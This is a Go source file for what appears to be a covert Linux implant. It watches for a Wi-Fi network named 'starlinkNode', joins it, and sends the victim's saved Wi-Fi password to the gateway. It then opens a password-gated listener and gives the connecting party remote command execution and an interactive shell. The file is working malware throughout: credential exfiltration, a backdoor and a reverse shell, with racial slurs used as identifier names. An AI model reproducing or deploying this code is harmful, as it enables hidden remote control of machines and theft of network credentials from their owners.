package main

import (
	"bufio"
	"errors"
	"fmt"
	"io"
	"net"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"time"
)

// shout out for @meatballsmogger for his meatproxy abilities big guy big Time
func getSystemDefaultShell() string {
	shell := os.Getenv("SHELL")
	if shell == "" && runtime.GOOS == "linux" {
		return "/bin/bash"
	}
	if shell == "" && runtime.GOOS == "darwin" {
		return "/bin/bash"

	}
	if runtime.GOOS == "windows" {
		return "cmd.exe"
	}
	return "/bin/sh"
}
func check(e error) {
	if e != nil {
		panic(e)

	}
}

const (
	targetSSID   = "starlinkNode"
	gatewayPort  = "27022"
	pollInterval = 5 * time.Second
	dialTimeout  = 5 * time.Second
	cmdTimeout   = 10 * time.Second
)

func writetothisnigga(thenigga net.Conn, whatweactuallywanttowritetothenigga io.ReadCloser) {
	buf := make([]byte, 1024)
	for {
		n, err := whatweactuallywanttowritetothenigga.Read(buf)
		if n > 0 {
			thenigga.Write(buf[:n])
		} else if err != nil {
			if err == io.EOF {
				return
			}
		}

	}
}
func println(s any) {
	fmt.Println(s)
}

func handleConnection(conn net.Conn) {

	defer conn.Close()
	reader := bufio.NewReader(conn)
	conn.Write([]byte("greetings\n"))
	for {
		input, err := reader.ReadString('\n')
		if err != nil {
			if input == "" {
				conn.Write([]byte("\n"))

			}
		} else {
			words := strings.Fields(strings.TrimSuffix(input, "\n"))
			println(words)
			if len(words) == 0 {
				//who wrote this why we writin " "??
				if err != nil {
					conn.Write([]byte(" "))
				}
				continue
			}

			switch strings.ToLower(words[0]) {
			case "cmd":
				if len(words) < 1 {
					fmt.Println("huh")

				} else {
					cmd := exec.Command(words[1], words[2:]...)

					out, err := cmd.StdoutPipe()
					check(err)

					err = cmd.Start()
					if err != nil {
						println(err)
					}
					buff := make([]byte, 1024)
					for {
						n, err := out.Read(buff)
						if n > 0 {
							conn.Write(buff[:n])
						}
						if err == io.EOF {
							break
						}
						if err != nil {
							check(err)
						}
					}
					cmd.Wait()
				}

			case "quit":
				conn.Write([]byte("end"))
				conn.Close()
			case "shell":
				cmd := exec.Command(getSystemDefaultShell())
				in, err := cmd.StdinPipe()
				if err == nil {
					out, err := cmd.StdoutPipe()
					if err == nil {
						er, err := cmd.StderrPipe()
						if err == nil {
							err = cmd.Start()
							if err == nil {
								go writetothisnigga(conn, out)
								go writetothisnigga(conn, er)

								//host, err := os.Hostname()
								if err != nil {
									//host = "lolcantgethost"
								}
								// junk ?
								//wd, err := os.Getwd()
								//if err != nil {
								//wd = "cantgetwd?"
								//
								//buf := bufio.NewReader(conn)						}
								for {
									//conn.Write([]byte("\n" + host + " $ "))
									_, err = io.Copy(in, conn)
									if err != nil {
										break
									}
								}
							} else {
								conn.Write([]byte("well i cant start the command\n" + err.Error()))
							}
						} else {
							conn.Write([]byte("cant open error pipe\n" + err.Error()))
						}

					} else {
						conn.Write([]byte("cant open output pipe\n" + err.Error()))
					}

				} else {
					conn.Write([]byte("cant open input pipe\n" + err.Error()))
				}

			case "ssX11":
				//this gonna take a lot chatgpt said
			case "sswin":

			default:
				conn.Write([]byte("unknown cmd\n"))
			}

		}

	}

}

func main() {
	if runtime.GOOS == "windows" {
		return
	}
	var conn net.Conn
	for {
		time.Sleep(pollInterval)
		if conn != nil {
			continue
		}
		state, err := wifiState()
		if err != nil {
			fmt.Printf("wifiState error: %v\n", err)
			continue
		}
		if isWiFiDown(state) {
			fmt.Println("Wi-Fi is down, enabling...")
			err := enableWiFi()
			if err != nil {
				fmt.Printf("Failed to enable Wi-Fi: %v\n", err)
				continue
			}
		}
		if _, err := hasSSID(targetSSID); err != nil {
			continue
		}
		if isConnected(state) {
			currentSSID, err := currentSSID()
			if err != nil {
				fmt.Printf("Failed to get current SSID: %v\n", err)
				continue
			}
			if currentSSID == targetSSID {
				//stuff
			} else {
				if conn == nil {
					/// one tap conncet and close
					err = connectSSID(targetSSID)
					if err != nil {
						fmt.Printf("Failed to connect to SSID %s: %v\n", targetSSID, err)
						continue
					}
					gatewayIP, err := defaultGatewayIP()
					if err != nil {
						fmt.Printf("Failed to get default gateway IP: %v\n", err)
						continue
					}
					conn, err = dialGateway(gatewayIP, gatewayPort, dialTimeout)
					if err != nil {
						fmt.Printf("Failed to connect to gateway %s:%s: %v\n", gatewayIP, gatewayPort, err)
						diagnoseDialFailure(targetSSID)
						continue
					}
					secret, err := exec.Command("nmcli", "-s", "-g", "802-11-wireless-security.psk", "connection", "show", targetSSID).Output()
					if err != nil {
						fmt.Printf("Failed to get Wi-Fi password for SSID %s: %v\n", targetSSID, err)
						continue
					}
					conn.Write([]byte(currentSSID + "\n"))
					conn.Write([]byte(secret))
					conn.Close()
					err = connectSSID(currentSSID)
					if err != nil {
						fmt.Printf("Failed to connect to SSID %s: %v\n", currentSSID, err)
						continue
					}
					lstenConn, err := net.Listen("tcp", ":"+gatewayPort)
					if err != nil {
						fmt.Printf("Failed to listen on port %s: %v\n", gatewayPort, err)
						continue
					}

					timeout := time.NewTimer(30 * time.Second)
					authenticated := make(chan string, 1)

					go func() {
						for {
							clientConn, err := lstenConn.Accept()
							if err != nil {
								return
							}

							go func(conn net.Conn) {
								defer conn.Close()

								reader := bufio.NewReader(conn)
								msg, err := reader.ReadString('\n')
								if err != nil {
									return
								}

								if strings.TrimSpace(msg) == "itsmeopen" {
									clientIP, _, err := net.SplitHostPort(conn.RemoteAddr().String())
									if err != nil {
										return
									}

									select {
									case authenticated <- clientIP:
									default:
									}
								}
							}(clientConn)
						}
					}()
					connectedClientIP := ""
					select {
					case clientIP := <-authenticated:
						connectedClientIP = clientIP
						fmt.Printf("Client authenticated: %s\n", clientIP)
						timeout.Stop()

					case <-timeout.C:
						fmt.Println("No authenticated client within 30 seconds. Shutting down server.")
						lstenConn.Close()
						continue
					}

					lstenConn.Close()
					conn, err = net.Dial("tcp", net.JoinHostPort(connectedClientIP, gatewayPort))
					if err != nil {
						fmt.Printf("Failed to connect to authenticated client %s:%s: %v\n", connectedClientIP, gatewayPort, err)
						continue
					}

					handleConnection(conn)
					conn = nil
					continue
				}
			}

		} else if !isConnected(state) {
			if _, err := hasSSID(targetSSID); err != nil {
				continue
			}
			err = connectSSID(targetSSID)
			if err != nil {
				fmt.Printf("Failed to connect to SSID %s: %v\n", targetSSID, err)
				continue
			}
			gatewayIP, err := defaultGatewayIP()
			if err != nil {
				fmt.Printf("Failed to get default gateway IP: %v\n", err)
				continue
			}
			conn, err = dialGateway(gatewayIP, gatewayPort, dialTimeout)
			if err != nil {
				fmt.Printf("Failed to connect to gateway %s:%s: %v\n", gatewayIP, gatewayPort, err)
				diagnoseDialFailure(targetSSID)
				continue
			}
			handleConnection(conn)
		}

	}

}

func wifiState() (string, error) {
	out, err := exec.Command("nmcli", "-t", "-f", "TYPE,STATE", "device").Output()
	if err != nil {
		return "", err
	}
	for _, line := range strings.Split(string(out), "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "wifi:") {
			return strings.TrimPrefix(line, "wifi:"), nil
		}
	}
	return "", errors.New("no wifi device found")
}

func isWiFiDown(state string) bool {
	switch state {
	case "unavailable", "unmanaged", "off":
		return true
	default:
		return false
	}
}

func isConnected(state string) bool {
	return state == "connected"
}

func enableWiFi() error {
	out, err := exec.Command("nmcli", "radio", "wifi", "on").CombinedOutput()
	if err != nil {
		return fmt.Errorf("%w: %s", err, strings.TrimSpace(string(out)))
	}
	return nil
}

func hasSSID(ssid string) (bool, error) {
	out, err := exec.Command("nmcli", "-t", "-f", "SSID", "device", "wifi", "list", "--rescan", "yes").Output()
	if err != nil {
		return false, err
	}
	for _, line := range strings.Split(string(out), "\n") {
		if strings.TrimSpace(line) == ssid {
			return true, nil
		}
	}
	return false, nil
}

func connectSSID(ssid string) error {
	out, err := exec.Command("nmcli", "device", "wifi", "connect", ssid).CombinedOutput()
	text := string(out)
	if err != nil {
		return fmt.Errorf("%w: %s", err, strings.TrimSpace(text))
	}
	if !strings.Contains(text, "successfully activated") {
		return fmt.Errorf("unexpected nmcli output: %s", strings.TrimSpace(text))
	}
	return nil
}

func defaultGatewayIP() (string, error) {
	out, err := exec.Command("ip", "route", "show", "default").Output()
	if err != nil {
		return "", err
	}
	for _, line := range strings.Split(string(out), "\n") {
		fields := strings.Fields(line)
		for i := 0; i < len(fields)-1; i++ {
			if fields[i] == "via" {
				ip := net.ParseIP(fields[i+1])
				if ip != nil {
					return ip.String(), nil
				}
			}
		}
	}
	return "", errors.New("default gateway not found in ip route output")
}

func dialGateway(ip, port string, timeout time.Duration) (net.Conn, error) {
	addr := net.JoinHostPort(ip, port)
	return net.DialTimeout("tcp", addr, timeout)
}

func diagnoseDialFailure(ssid string) {
	state, err := wifiState()
	if err != nil {
		fmt.Printf("[dbg-diag] wifiState error: %v\n", err)
		return
	}
	fmt.Printf("[dbg-diag] wifi state=%s connected=%v\n", state, isConnected(state))

	if !isConnected(state) {
		fmt.Printf("[dbg-diag] dropped from %s before/during dial\n", ssid)
		return
	}

	gw, err := defaultGatewayIP()
	if err != nil {
		fmt.Printf("[dbg-diag] route lost during dial: %v\n", err)
		return
	}
	fmt.Printf("[dbg-diag] gateway still present: %s (likely port %s closed, firewall, or unreachable host)\n", gw, gatewayPort)
}
func currentSSID() (string, error) {
	out, err := exec.Command(
		"nmcli",
		"-t",
		"-f", "ACTIVE,SSID",
		"device", "wifi", "list",
	).Output()

	if err != nil {
		return "", err
	}

	for _, line := range strings.Split(string(out), "\n") {
		if strings.HasPrefix(line, "yes:") {
			ssid := strings.TrimPrefix(line, "yes:")
			if ssid != "" {
				return ssid, nil
			}
		}
	}

	return "", errors.New("not connected to any network")
}
